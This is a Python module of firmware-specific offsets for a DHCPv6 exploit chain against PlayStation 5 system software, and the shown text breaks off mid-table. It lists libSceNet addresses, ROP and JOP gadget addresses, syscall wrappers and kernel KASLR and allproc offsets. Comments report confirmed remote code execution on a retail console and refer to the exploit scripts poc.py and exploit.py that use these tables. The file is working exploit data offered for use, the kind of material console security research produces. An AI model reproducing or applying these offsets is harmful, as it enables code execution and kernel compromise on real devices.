"""Firmware-specific offsets for the DHCPv6 exploit chain (4.03–13.60).

44 firmware versions across 4 offset tables:
  SCENET     — libSceNet function addresses, PLT stubs, GOT entries, globals
  LC_GADGETS — libSceLibcInternal ROP gadgets (pop/pivot/store/call)
  LK_WRAPPERS — libkernel_sys syscall wrappers and JOP gadgets
  KERNEL     — KASLR leak return address, cpus, ntpadj, allproc

Generation quirks handled per-table:
  4.xx–5.xx: GOT at 0x3C000, no pop_rdx (uses mov_rdx_rsi fallback)
  6.xx:      GOT at 0x40000, no mov_r8 in LK (uses LC call_rax fallback)
  7.xx:      GOT at 0x44000, BSS at 0x48000 (all globals shifted +0x4000)
  8.xx+:     GOT at 0x40000, native pop_rdx + LK mov_r8_rbx_call_r14

Relapse kernel exploit offsets (sysctl OID addresses) in chains/relapse_offsets.py.
"""

# ═══════════════════════════════════════════════════════════════════
# libSceNet — DHCPv6 exploit chain (poc.py, exploit.py)
# ═══════════════════════════════════════════════════════════════════

_SCENET_13_20 = {
    'buf_recv':       0x49170,
    'buf_hdr':        0x49148,
    'data_start':     0x49160,
    'timer_mgr':      0x65228,
    'session_head':   0x65218,
    'dispatcher':     0x19200,
    'sendnotif':      0x17140,
    'build_request':  0x1E9D0,
    'pool_start':     0x440A8,
    'pool_end':       0x640A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x406E0,
    'got_close':      0x406E8,

    'plt_memcpy':     0x31690,
    'plt_socketex':   0x316F0,
    'plt_bind':       0x31700,
    'plt_listen':     0x31710,
    'plt_accept':     0x31720,
    'plt_ioctl':      0x317D0,
    'plt_read':       0x31850,
    'plt_usleep':     0x31910,
    'plt_pthread_create': 0x318C0,
    'plt_pthread_join':   0x31900,
    'plt_pthread_mutex_unlock': 0x31990,

    'signal_eventloop': 0x205D0,
    'thread_exit':    0x1BA0,
    'sync_signal':    0x1DD0,
    'sync_obj_ptr':   0x40018,

    'set_sysctl':     0x2D070,
    'get_sysctl':     0x2D430,
}

# 14.00 — OOB read + DNS overflow + userland notification RCE confirmed on a
# retail PS5 (2026-12-22, poc.py --firmware 14.00). buf_recv was derived
# on-target from the Exchange-1 leak (13.20's 0x49170 + 0x118 of struct drift);
# all other values re-derived from the 14.00 libSceNet.sprx in rizin. The
# relapse kernel exploit is patched on 14.00, so exploit.py's full chain is not
# supported here — this entry drives vuln_test.py and poc.py (the userland PoC).
# Note: craft_exploit must offer a GLOBAL-unicast IA_ADDR (2001:db8::1); 14.00's
# OPT_IA_ADDR accept gate rejects link-local, which blocks the whole chain.
_SCENET_14_00 = {
    'buf_recv':       0x49288,
    'buf_hdr':        0x49260,
    'data_start':     0x49278,
    'timer_mgr':      0x65228,
    'session_head':   0x65218,
    'dispatcher':     0x19090,
    'sendnotif':      0x17020,
    'build_request':  0x1E8E0,
    'pool_start':     0x440A8,
    'pool_end':       0x640A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x40700,
    'got_close':      0x40708,

    # libSceNet PLT stubs (import table re-ordered vs 13.20 — re-derived by NID)
    'plt_memcpy':     0x31480,
    'plt_socketex':   0x314E0,
    'plt_bind':       0x314F0,
    'plt_listen':     0x31500,
    'plt_accept':     0x31510,
    'plt_read':       0x31640,
    'plt_usleep':     0x31700,
}

_SCENET_4_03 = {
    'buf_recv':       0x45170,
    'buf_hdr':        0x45148,
    'data_start':     0x45160,
    'timer_mgr':      0x61228,
    'session_head':   0x61218,
    'dispatcher':     0x18450,
    'sendnotif':      0x163C0,
    'build_request':  0x1DF70,
    'pool_start':     0x400A8,
    'pool_end':       0x600A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x3C8E8,
    'got_close':      0x3C8F0,

    'plt_memcpy':     0x2E300,
    'plt_socketex':   0x2E360,
    'plt_bind':       0x2E370,
    'plt_listen':     0x2E380,
    'plt_accept':     0x2E390,
    'plt_ioctl':      0x2E440,
    'plt_read':       0x2E4C0,
    'plt_usleep':     0x2E580,
    'plt_pthread_create': 0x2E530,
    'plt_pthread_join':   0x2E570,
    'plt_pthread_mutex_unlock': 0x2E600,

    'signal_eventloop': 0x1B060,
    'thread_exit':    0x1B20,
    'sync_signal':    0x1D70,
    'sync_obj_ptr':   0x3C018,

    'set_sysctl':     0x29D60,
    'get_sysctl':     0x2A230,
}

_SCENET_5_00 = {
    'buf_recv':       0x45170,
    'buf_hdr':        0x45148,
    'data_start':     0x45160,
    'timer_mgr':      0x61228,
    'session_head':   0x61218,
    'dispatcher':     0x18DF0,
    'sendnotif':      0x16D80,
    'build_request':  0x1E810,
    'pool_start':     0x400A8,
    'pool_end':       0x600A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x3C6E0,
    'got_close':      0x3C6E8,

    'plt_memcpy':     0x2EF80,
    'plt_socketex':   0x2EFE0,
    'plt_bind':       0x2EFF0,
    'plt_listen':     0x2F000,
    'plt_accept':     0x2F010,
    'plt_ioctl':      0x2F0C0,
    'plt_read':       0x2F140,
    'plt_usleep':     0x2F200,
    'plt_pthread_create': 0x2F1B0,
    'plt_pthread_join':   0x2F1F0,
    'plt_pthread_mutex_unlock': 0x2F280,

    'signal_eventloop': 0x1D260,
    'thread_exit':    0x1B30,
    'sync_signal':    0x1D80,
    'sync_obj_ptr':   0x3C018,

    'set_sysctl':     0x2A9E0,
    'get_sysctl':     0x2B330,
}

_SCENET_6_00 = {
    'buf_recv':       0x49170,
    'buf_hdr':        0x49148,
    'data_start':     0x49160,
    'timer_mgr':      0x65228,
    'session_head':   0x65218,
    'dispatcher':     0x187C0,
    'sendnotif':      0x167C0,
    'build_request':  0x1E1D0,
    'pool_start':     0x440A8,
    'pool_end':       0x640A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x406E0,
    'got_close':      0x406E8,

    'plt_memcpy':     0x2FD00,
    'plt_socketex':   0x2FD60,
    'plt_bind':       0x2FD70,
    'plt_listen':     0x2FD80,
    'plt_accept':     0x2FD90,
    'plt_ioctl':      0x2FE40,
    'plt_read':       0x2FEC0,
    'plt_usleep':     0x2FF80,
    'plt_pthread_create': 0x2FF30,
    'plt_pthread_join':   0x2FF70,
    'plt_pthread_mutex_unlock': 0x30000,

    'signal_eventloop': 0x1E1D0,
    'thread_exit':    0x1B30,
    'sync_signal':    0x1DA0,
    'sync_obj_ptr':   0x40018,

    'set_sysctl':     0x2B870,
    'get_sysctl':     0x2C100,
}

_SCENET_7_00 = {
    'buf_recv':       0x4D170,
    'buf_hdr':        0x4D148,
    'data_start':     0x4D160,
    'timer_mgr':      0x69228,
    'session_head':   0x69218,
    'dispatcher':     0x18F20,
    'sendnotif':      0x16F60,
    'build_request':  0x1E900,
    'pool_start':     0x480A8,
    'pool_end':       0x680A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x44700,
    'got_close':      0x44708,

    'plt_memcpy':     0x309D0,
    'plt_socketex':   0x30A30,
    'plt_bind':       0x30A40,
    'plt_listen':     0x30A50,
    'plt_accept':     0x30A60,
    'plt_ioctl':      0x30B10,
    'plt_read':       0x30B90,
    'plt_usleep':     0x30C50,
    'plt_pthread_create': 0x30C00,
    'plt_pthread_join':   0x30C40,
    'plt_pthread_mutex_unlock': 0x30CD0,

    'signal_eventloop': 0x1F460,
    'thread_exit':    0x1B90,
    'sync_signal':    0x1DB0,
    'sync_obj_ptr':   0x44018,

    'set_sysctl':     0x2C440,
    'get_sysctl':     0x2D140,
}

_SCENET_8_00 = {
    'buf_recv':       0x49170,
    'buf_hdr':        0x49148,
    'data_start':     0x49160,
    'timer_mgr':      0x65228,
    'session_head':   0x65218,
    'dispatcher':     0x198B0,
    'sendnotif':      0x17850,
    'build_request':  0x1F130,
    'pool_start':     0x440A8,
    'pool_end':       0x640A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x406E0,
    'got_close':      0x406E8,

    'plt_memcpy':     0x31790,
    'plt_socketex':   0x317F0,
    'plt_bind':       0x31800,
    'plt_listen':     0x31810,
    'plt_accept':     0x31820,
    'plt_ioctl':      0x318D0,
    'plt_read':       0x31950,
    'plt_usleep':     0x31A10,
    'plt_pthread_create': 0x319C0,
    'plt_pthread_join':   0x31A00,
    'plt_pthread_mutex_unlock': 0x31A90,

    'signal_eventloop': 0x20330,
    'thread_exit':    0x1B70,
    'sync_signal':    0x1D90,
    'sync_obj_ptr':   0x40018,

    'set_sysctl':     0x2D260,
    'get_sysctl':     0x2D700,
}

_SCENET_9_00 = {
    'buf_recv':       0x49170,
    'buf_hdr':        0x49148,
    'data_start':     0x49160,
    'timer_mgr':      0x65228,
    'session_head':   0x65218,
    'dispatcher':     0x19140,
    'sendnotif':      0x17110,
    'build_request':  0x1E860,
    'pool_start':     0x440A8,
    'pool_end':       0x640A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x406E0,
    'got_close':      0x406E8,

    'plt_memcpy':     0x31440,
    'plt_socketex':   0x314A0,
    'plt_bind':       0x314B0,
    'plt_listen':     0x314C0,
    'plt_accept':     0x314D0,
    'plt_ioctl':      0x31580,
    'plt_read':       0x31600,
    'plt_usleep':     0x316C0,
    'plt_pthread_create': 0x31670,
    'plt_pthread_join':   0x316B0,
    'plt_pthread_mutex_unlock': 0x31740,

    'signal_eventloop': 0x20440,
    'thread_exit':    0x1B70,
    'sync_signal':    0x1D90,
    'sync_obj_ptr':   0x40018,

    'set_sysctl':     0x2CEE0,
    'get_sysctl':     0x2D2B0,
}

_SCENET_10_00 = {
    'buf_recv':       0x49170,
    'buf_hdr':        0x49148,
    'data_start':     0x49160,
    'timer_mgr':      0x65228,
    'session_head':   0x65218,
    'dispatcher':     0x19260,
    'sendnotif':      0x17080,
    'build_request':  0x1EA60,
    'pool_start':     0x440A8,
    'pool_end':       0x640A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x406E0,
    'got_close':      0x406E8,

    'plt_memcpy':     0x31740,
    'plt_socketex':   0x317A0,
    'plt_bind':       0x317B0,
    'plt_listen':     0x317C0,
    'plt_accept':     0x317D0,
    'plt_ioctl':      0x31880,
    'plt_read':       0x31900,
    'plt_usleep':     0x319C0,
    'plt_pthread_create': 0x31970,
    'plt_pthread_join':   0x319B0,
    'plt_pthread_mutex_unlock': 0x31A40,

    'signal_eventloop': 0x20680,
    'thread_exit':    0x1B90,
    'sync_signal':    0x1DC0,
    'sync_obj_ptr':   0x40018,

    'set_sysctl':     0x2D0E0,
    'get_sysctl':     0x2D1B0,
}

_SCENET_11_00 = {
    'buf_recv':       0x49170,
    'buf_hdr':        0x49148,
    'data_start':     0x49160,
    'timer_mgr':      0x65228,
    'session_head':   0x65218,
    'dispatcher':     0x19270,
    'sendnotif':      0x17090,
    'build_request':  0x1EA80,
    'pool_start':     0x440A8,
    'pool_end':       0x640A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x406E0,
    'got_close':      0x406E8,

    'plt_memcpy':     0x317C0,
    'plt_socketex':   0x31820,
    'plt_bind':       0x31830,
    'plt_listen':     0x31840,
    'plt_accept':     0x31850,
    'plt_ioctl':      0x31900,
    'plt_read':       0x31980,
    'plt_usleep':     0x31A40,
    'plt_pthread_create': 0x319F0,
    'plt_pthread_join':   0x31A30,
    'plt_pthread_mutex_unlock': 0x31AC0,

    'signal_eventloop': 0x20680,
    'thread_exit':    0x1BA0,
    'sync_signal':    0x1DD0,
    'sync_obj_ptr':   0x40018,

    'set_sysctl':     0x2D110,
    'get_sysctl':     0x2D1E0,
}

_SCENET_12_70 = {
    'buf_recv':       0x49170,
    'buf_hdr':        0x49148,
    'data_start':     0x49160,
    'timer_mgr':      0x65228,
    'session_head':   0x65218,
    'dispatcher':     0x19170,
    'sendnotif':      0x170C0,
    'build_request':  0x1E940,
    'pool_start':     0x440A8,
    'pool_end':       0x640A4,
    'n_align':        0x4000,
    'n_range':        (0x800000000, 0x840000000),

    'got_memset':     0x406E0,
    'got_close':      0x406E8,

    'plt_memcpy':     0x315E0,
    'plt_socketex':   0x31640,
    'plt_bind':       0x31650,
    'plt_listen':     0x31660,
    'plt_accept':     0x31670,
    'plt_ioctl':      0x31720,
    'plt_read':       0x317A0,
    'plt_usleep':     0x31860,
    'plt_pthread_create': 0x31810,
    'plt_pthread_join':   0x31850,
    'plt_pthread_mutex_unlock': 0x318E0,

    'signal_eventloop': 0x20540,
    'thread_exit':    0x1BA0,
    'sync_signal':    0x1DD0,
    'sync_obj_ptr':   0x40018,

    'set_sysctl':     0x2CFF0,
    'get_sysctl':     0x2D3B0,
}

SCENET = {
    '4.03':  _SCENET_4_03,
    '4.50':  _SCENET_4_03,
    '4.51':  _SCENET_4_03,
    '5.00':  _SCENET_5_00,
    '5.02':  _SCENET_5_00,
    '5.10':  _SCENET_5_00,
    '5.50':  _SCENET_5_00,
    '6.00':  _SCENET_6_00,
    '6.02':  _SCENET_6_00,
    '6.50':  _SCENET_6_00,
    '7.00':  _SCENET_7_00,
    '7.01':  _SCENET_7_00,
    '7.20':  _SCENET_7_00,
    '7.40':  _SCENET_7_00,
    '7.60':  _SCENET_7_00,
    '7.61':  _SCENET_7_00,
    '8.00':  _SCENET_8_00,
    '8.20':  _SCENET_8_00,
    '8.40':  _SCENET_8_00,
    '8.60':  _SCENET_8_00,
    '9.00':  _SCENET_9_00,
    '9.20':  _SCENET_9_00,
    '9.40':  _SCENET_9_00,
    '9.60':  _SCENET_9_00,
    '10.00': _SCENET_10_00,
    '10.01': _SCENET_10_00,
    '10.20': _SCENET_10_00,
    '10.40': _SCENET_10_00,
    '10.60': _SCENET_10_00,
    '11.00': _SCENET_11_00,
    '11.20': _SCENET_11_00,
    '11.40': _SCENET_11_00,
    '11.60': _SCENET_11_00,
    '12.00': _SCENET_12_70,
    '12.02': _SCENET_12_70,
    '12.20': _SCENET_12_70,
    '12.40': _SCENET_12_70,
    '12.60': _SCENET_12_70,
    '12.70': _SCENET_12_70,
    '13.00': _SCENET_13_20,
    '13.20': _SCENET_13_20,
    '13.40': _SCENET_13_20,
    '13.42': _SCENET_13_20,
    '13.60': _SCENET_13_20,
    '14.00': _SCENET_14_00,
}

# ═══════════════════════════════════════════════════════════════════
# libSceLibcInternal — ROP gadgets
# ═══════════════════════════════════════════════════════════════════

_LC_13_20 = {
    'pop_rdi':       0x33CA2,
    'pop_rsi':       0x3B109,
    'pop_rdx':       0x5A7C3,
    'pop_rax':       0x463CE,
    'pop_rcx':       0x468F3,
    'pivot':         0x39B42,
    'store':         0x18267,
    'load_rdi':      0x360F0,
    'ret':           0x33CA3,
    'pop_rbx_r14':   0x3B107,
    'add_rax_rdi':   0x409F8,
    'call_rax':      0x51,
    'jmp_rax':       0x92,
    'memset_entry':  0x14700,
}

_LC_12_70 = {
    'pop_rdi':       0x3A882,
    'pop_rsi':       0x4439C,
    'pop_rdx':       0x37515,
    'pop_rax':       0x075E4,
    'pop_rcx':       0x447B3,
    'pivot':         0x40622,
    'store':         0x19817,
    'load_rdi':      0x3CCF0,
    'ret':           0x3A883,
    'pop_rbx_r14':   0xCFC39,
    'add_rax_rdi':   0x10AEC8,
    'call_rax':      0x00051,
    'jmp_rax':       0x00092,
    'memset_entry':  0x15BF0,
}

_LC_4_03 = {
    'pop_rdi':       0x43672,
    'pop_rsi':       0x48A60,
    'pop_rax':       0x46CF3,
    'pop_rcx':       0x46A8A,
    'pivot':         0x4366E,
    'store':         0x95BC7,
    'load_rdi':      0x5F0DB,
    'ret':           0x43673,
    'pop_rbx_r14':   0xD1721,
    'add_rax_rdi':   0xD376B,
    'call_rax':      0x00051,
    'jmp_rax':       0x00092,
    'memset_entry':  0x148F0,
    'mov_r8_rbx_call_rax': 0x3EF0B,
    'mov_rdx_rsi':   0xCFEE8,
}

_LC_5_00 = {
    'pop_rdi':       0x40146,
    'pop_rsi':       0x45520,
    'pop_rax':       0x437C4,
    'pop_rcx':       0x43558,
    'pivot':         0x40142,
    'store':         0x18E67,
    'load_rdi':      0x5BB4B,
    'ret':           0x40147,
    'pop_rbx_r14':   0xCFBEC,
    'add_rax_rdi':   0xD1BFB,
    'call_rax':      0x00051,
    'jmp_rax':       0x00092,
    'memset_entry':  0x14D70,
    'mov_r8_rbx_call_rax': 0x3BC7B,
    'mov_rdx_rsi':   0xCE3E8,
}

_LC_6_00 = {
    'pop_rdi':       0x3EFE6,
    'pop_rsi':       0x4265F,
    'pop_rdx':       0x565E7,
    'pop_rax':       0x434B9,
    'pop_rcx':       0x43237,
    'pivot':         0x3EFE2,
    'store':         0x18D37,
    'load_rdi':      0x59FBB,
    'ret':           0x3EFE7,
    'pop_rbx_r14':   0xCDE18,
    'call_rax':      0x00051,
    'jmp_rax':       0x00092,
    'memset_entry':  0x14CC0,
    'mov_r8_rbx_call_rax': 0x3AB5B,
}

_LC_7_00 = {
    'pop_rdi':       0x3A842,
    'pop_rsi':       0x43BCB,
    'pop_rdx':       0x57C87,
    'pop_rax':       0x43AA1,
    'pop_rcx':       0x43FDA,
    'pivot':         0x406F2,
    'store':         0x18F67,
    'load_rdi':      0x5B63B,
    'ret':           0x3A843,
    'pop_rbx_r14':   0xCF508,
    'call_rax':      0x00051,
    'jmp_rax':       0x00092,
    'memset_entry':  0x14E70,
    'mov_r8_rbx_call_rax': 0x3C2AB,
}

_LC_8_00 = {
    'pop_rdi':       0x39C30,
    'pop_rsi':       0x42E7B,
    'pop_rdx':       0x5766D,
    'pop_rax':       0x43558,
    'pop_rcx':       0x43C07,
    'pivot':         0x3FA22,
    'store':         0x18DC7,
    'load_rdi':      0x5AF7B,
    'ret':           0x39C31,
    'pop_rbx_r14':   0xCE828,
    'call_rax':      0x00051,
    'jmp_rax':       0x00092,
    'memset_entry':  0x14CE0,
}

_LC_9_00 = {
    'pop_rdi':       0x39A22,
    'pop_rsi':       0x42E0D,
    'pop_rdx':       0x5719D,
    'pop_rax':       0x43339,
    'pop_rcx':       0x439A7,
    'pivot':         0x3F7D2,
    'store':         0x18CB7,
    'load_rdi':      0x3BED6,
    'ret':           0x39A23,
    'pop_rbx_r14':   0xCCEAB,
    'call_rax':      0x00051,
    'jmp_rax':       0x00092,
    'memset_entry':  0x14B90,
}

_LC_10_00 = {
    'pop_rdi':       0x39CA2,
    'pop_rsi':       0x431ED,
    'pop_rdx':       0x570CD,
    'pop_rax':       0x43719,
    'pop_rcx':       0x43D8A,
    'pivot':         0x3FB52,
    'store':         0x191F7,
    'load_rdi':      0x3C146,
    'ret':           0x39CA3,
    'pop_rbx_r14':   0xCC18B,
    'call_rax':      0x00051,
    'jmp_rax':       0x00092,
    'memset_entry':  0x15170,
}

_LC_11_00 = {
    'pop_rdi':       0x39CE2,
    'pop_rsi':       0x43B9D,
    'pop_rdx':       0x57B63,
    'pop_rax':       0x438BE,
    'pop_rcx':       0x44746,
    'pivot':         0x3FBE2,
    'store':         0x18FA7,
    'load_rdi':      0x3C1E6,
    'ret':           0x3A890,
    'pop_rbx_r14':   0xCDEC9,
    'call_rax':      0x00051,
    'jmp_rax':       0x00092,
    'memset_entry':  0x14E80,
}

_LC_12_60 = dict(_LC_12_70)
_LC_12_60['pop_rdx'] = 0x58683

LC_GADGETS = {
    '4.03':  _LC_4_03,
    '4.50':  _LC_4_03,
    '4.51':  _LC_4_03,
    '5.00':  _LC_5_00,
    '5.02':  _LC_5_00,
    '5.10':  _LC_5_00,
    '5.50':  _LC_5_00,
    '6.00':  _LC_6_00,
    '6.02':  _LC_6_00,
    '6.50':  _LC_6_00,
    '7.00':  _LC_7_00,
    '7.01':  _LC_7_00,
    '7.20':  _LC_7_00,
    '7.40':  _LC_7_00,
    '7.60':  _LC_7_00,
    '7.61':  _LC_7_00,
    '8.00':  _LC_8_00,
    '8.20':  _LC_8_00,
    '8.40':  _LC_8_00,
    '8.60':  _LC_8_00,
    '9.00':  _LC_9_00,
    '9.20':  _LC_9_00,
    '9.40':  _LC_9_00,
    '9.60':  _LC_9_00,
    '10.00': _LC_10_00,
    '10.01': _LC_10_00,
    '10.20': _LC_10_00,
    '10.40': _LC_10_00,
    '10.60': _LC_10_00,
    '11.00': _LC_11_00,
    '11.20': _LC_11_00,
    '11.40': _LC_11_00,
    '11.60': _LC_11_00,
    '12.00': _LC_12_60,
    '12.02': _LC_12_60,
    '12.20': _LC_12_60,
    '12.40': _LC_12_60,
    '12.60': _LC_12_60,
    '12.70': _LC_12_70,
    '13.00': _LC_13_20,
    '13.20': _LC_13_20,
    '13.40': _LC_13_20,
    '13.42': _LC_13_20,
    '13.60': _LC_13_20,
}

# ═══════════════════════════════════════════════════════════════════
# libkernel_sys — syscall wrappers and gadgets
# ═══════════════════════════════════════════════════════════════════

_LK_13_20 = {
    'read':              0x0430,
    'write':             0x0450,
    'close':             0x0490,
    'getpid':            0x05B0,
    'sendmsg':           0x0690,
    'recvfrom':          0x06D0,
    'fcntl':             0x0B50,
    'socket':            0x0BD0,
    'connect':           0x0BF0,
    'setsockopt':        0x0CB0,
    'socketpair':        0x0F30,
    'sysctl':            0x1170,
    'mmap':              0x1FB0,
    'pipe2':             0x34F0,
    'aio_submit_cmd':    0x32B0,
    'aio_multi_wait':    0x31F0,
    'aio_multi_poll':    0x3210,
    'aio_multi_cancel':  0x3250,
    'aio_multi_delete':  0x31D0,
    'aio_submit_rm':     0x17620,
    'aio_wait_single':   0x17430,
    'aio_submit_read':   0x175E0,
    'sysctlbyname':      0x12260,
    '__sysctl':          0x1170,
    'jitshm_create':     0x2370,
    'jitshm_alias':      0x2390,
    'aio_wait_jop':      0x17468,

    'close_entry':       0x0490,

    'pop_rbx_r14':       0x2F3DF,
    'mov_r8_rbx_call_r14': 0x2BEBE,
    'clean_syscall':     0x3D7,
    'kernel_dlsym':      0x36900,
}

_LK_12_00 = dict(_LK_13_20)
_LK_12_00.update({
    'aio_submit_read':   0x175D0,
    'aio_wait_single':   0x17420,
    'aio_submit_rm':     0x17610,
    'aio_wait_jop':      0x17458,
    'kernel_dlsym':      0x36500,
    'pop_rbx_r14':       0x2F01F,
    'mov_r8_rbx_call_r14': 0x2BAFE,
    'clean_syscall':     0x003D7,
})

_LK_12_70 = dict(_LK_13_20)
_LK_12_70.update({
    'aio_submit_read':   0x175D0,
    'aio_wait_single':   0x17420,
    'aio_submit_rm':     0x17610,
    'aio_wait_jop':      0x17458,
    'kernel_dlsym':      0x365C0,
    'pop_rbx_r14':       0x2F0DF,
    'mov_r8_rbx_call_r14': 0x2BBBE,
    'clean_syscall':     0x003D7,
})

_LK_11_00 = dict(_LK_13_20)
_LK_11_00.update({
    'aio_submit_read':   0x175C0,
    'aio_wait_single':   0x17420,
    'aio_submit_rm':     0x17600,
    'kernel_dlsym':      0x35E20,
    'sysctlbyname':      0x12240,
    'pop_rbx_r14':       0x2EA0F,
    'mov_r8_rbx_call_r14': 0x2B4FE,
    'clean_syscall':     0x003D7,
})

_LK_4_03 = dict(_LK_13_20)
_LK_4_03.update({
    'kernel_dlsym':      0x32400,
    'sysctlbyname':      0x12260,
    'pop_rbx_r14':       0x2B40D,
    'clean_syscall':     0x003D7,
})
del _LK_4_03['mov_r8_rbx_call_r14']
del _LK_4_03['aio_submit_read']
del _LK_4_03['aio_submit_rm']
del _LK_4_03['aio_wait_single']

_LK_5_00 = dict(_LK_13_20)
_LK_5_00.update({
    'kernel_dlsym':      0x32D90,
    'sysctlbyname':      0x121F0,
    'pop_rbx_r14':       0x2BC29,
    'clean_syscall':     0x003D7,
})
del _LK_5_00['mov_r8_rbx_call_r14']
del _LK_5_00['aio_submit_read']
del _LK_5_00['aio_submit_rm']
del _LK_5_00['aio_wait_single']

_LK_5_50 = dict(_LK_5_00)
_LK_5_50['kernel_dlsym'] = 0x32E60
_LK_5_50['pop_rbx_r14'] = 0x2BCF9

_LK_6_00 = dict(_LK_13_20)
_LK_6_00.update({
    'aio_wait_single':   0x168D0,
    'kernel_dlsym':      0x33CF0,
    'sysctlbyname':      0x12190,
    'pop_rbx_r14':       0x2C7EB,
    'clean_syscall':     0x003D7,
})
del _LK_6_00['mov_r8_rbx_call_r14']
del _LK_6_00['aio_submit_read']
del _LK_6_00['aio_submit_rm']

_LK_6_50 = dict(_LK_6_00)
_LK_6_50['kernel_dlsym'] = 0x33D60
_LK_6_50['pop_rbx_r14'] = 0x2C85B

_LK_7_00 = dict(_LK_13_20)
_LK_7_00.update({
    'aio_submit_read':   0x17410,
    'aio_wait_single':   0x17270,
    'aio_submit_rm':     0x17470,
    'kernel_dlsym':      0x34B40,
    'sysctlbyname':      0x121D0,
    'pop_rbx_r14':       0x2D609,
    'clean_syscall':     0x003D7,
})
del _LK_7_00['mov_r8_rbx_call_r14']

_LK_7_20 = dict(_LK_7_00)
_LK_7_20['kernel_dlsym'] = 0x34B60

_LK_8_00 = dict(_LK_13_20)
_LK_8_00.update({
    'aio_submit_read':   0x17530,
    'aio_wait_single':   0x17390,
    'aio_submit_rm':     0x17560,
    'kernel_dlsym':      0x34FD0,
    'sysctlbyname':      0x12220,
    'pop_rbx_r14':       0x2DAD8,
    'mov_r8_rbx_call_r14': 0x2A66E,
    'clean_syscall':     0x003D7,
})

_LK_9_00 = dict(_LK_13_20)
_LK_9_00.update({
    'aio_submit_read':   0x175E0,
    'aio_wait_single':   0x17420,
    'aio_submit_rm':     0x17610,
    'kernel_dlsym':      0x35DD0,
    'sysctlbyname':      0x122B0,
    'pop_rbx_r14':       0x2E918,
    'mov_r8_rbx_call_r14': 0x2B4AE,
    'clean_syscall':     0x003D7,
})

_LK_10_00 = dict(_LK_13_20)
_LK_10_00.update({
    'aio_submit_read':   0x175D0,
    'aio_wait_single':   0x17410,
    'aio_submit_rm':     0x17600,
    'kernel_dlsym':      0x356B0,
    'sysctlbyname':      0x12260,
    'pop_rbx_r14':       0x2E2DF,
    'mov_r8_rbx_call_r14': 0x2ADEE,
    'clean_syscall':     0x003D7,
})

LK_WRAPPERS = {
    '4.03':  _LK_4_03,
    '4.50':  _LK_4_03,
    '4.51':  _LK_4_03,
    '5.00':  _LK_5_00,
    '5.02':  _LK_5_00,
    '5.10':  _LK_5_00,
    '5.50':  _LK_5_50,
    '6.00':  _LK_6_00,
    '6.02':  _LK_6_00,
    '6.50':  _LK_6_50,
    '7.00':  _LK_7_00,
    '7.01':  _LK_7_00,
    '7.20':  _LK_7_20,
    '7.40':  _LK_7_20,
    '7.60':  _LK_7_20,
    '7.61':  _LK_7_20,
    '8.00':  _LK_8_00,
    '8.20':  _LK_8_00,
    '8.40':  _LK_8_00,
    '8.60':  _LK_8_00,
    '9.00':  _LK_9_00,
    '9.20':  _LK_9_00,
    '9.40':  _LK_9_00,
    '9.60':  _LK_9_00,
    '10.00': _LK_10_00,
    '10.01': _LK_10_00,
    '10.20': _LK_10_00,
    '10.40': _LK_10_00,
    '10.60': _LK_10_00,
    '11.00': _LK_11_00,
    '11.20': _LK_11_00,
    '11.40': _LK_11_00,
    '11.60': _LK_11_00,
    '12.00': _LK_12_00,
    '12.02': _LK_12_00,
    '12.20': _LK_12_00,
    '12.40': _LK_12_70,
    '12.60': _LK_12_70,
    '12.70': _LK_12_70,
    '13.00': _LK_13_20,
    '13.20': _LK_13_20,
    '13.40': _LK_13_20,
    '13.42': _LK_13_20,
    '13.60': _LK_13_20,
}

# ═══════════════════════════════════════════════════════════════════
# Kernel — KASLR leak + allproc walk
# ═══════════════════════════════════════════════════════════════════

KERNEL = {
    '3.00':  {'rtmsg2_ret': 0xa1ab8a, 'cpus': 0x256d710, 'ntpadj': 0x186e9f8, 'allproc': 0x333dc58},
    '3.10':  {'rtmsg2_ret': 0xa1abca, 'cpus': 0x256d710, 'ntpadj': 0x186e9f8, 'allproc': 0x333dc58},
    '3.20':  {'rtmsg2_ret': 0xa1b08a, 'cpus': 0x256d710, 'ntpadj': 0x186e9f8, 'allproc': 0x333dc58},
    '4.00':  {'rtmsg2_ret': 0xa48c47, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '4.02':  {'rtmsg2_ret': 0xa48c97, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '4.03':  {'rtmsg2_ret': 0xa48d27, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '4.50':  {'rtmsg2_ret': 0xa48ed7, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '4.51':  {'rtmsg2_ret': 0xa49307, 'cpus': 0x260fd50, 'ntpadj': 0x190f758, 'allproc': 0x33edcb8},
    '5.00':  {'rtmsg2_ret': 0xa7884f, 'cpus': 0x273c6e0, 'ntpadj': 0x1a3efb8, 'allproc': 0x355dd00},
    '5.02':  {'rtmsg2_ret': 0xa7884f, 'cpus': 0x273c6e0, 'ntpadj': 0x1a3efb8, 'allproc': 0x355dd00},
    '5.10':  {'rtmsg2_ret': 0xa78a9f, 'cpus': 0x273c6e0, 'ntpadj': 0x1a3efb8, 'allproc': 0x355dd00},
    '5.50':  {'rtmsg2_ret': 0xa7988f, 'cpus': 0x273c820, 'ntpadj': 0x1a3efb8, 'allproc': 0x355dd00},
    '6.00':  {'rtmsg2_ret': 0xa9e7a0, 'cpus': 0x277e4c0, 'ntpadj': 0x1a7f478, 'allproc': 0x34c9d20},
    '6.02':  {'rtmsg2_ret': 0xa9e780, 'cpus': 0x277e4c0, 'ntpadj': 0x1a7f478, 'allproc': 0x34c9d20},
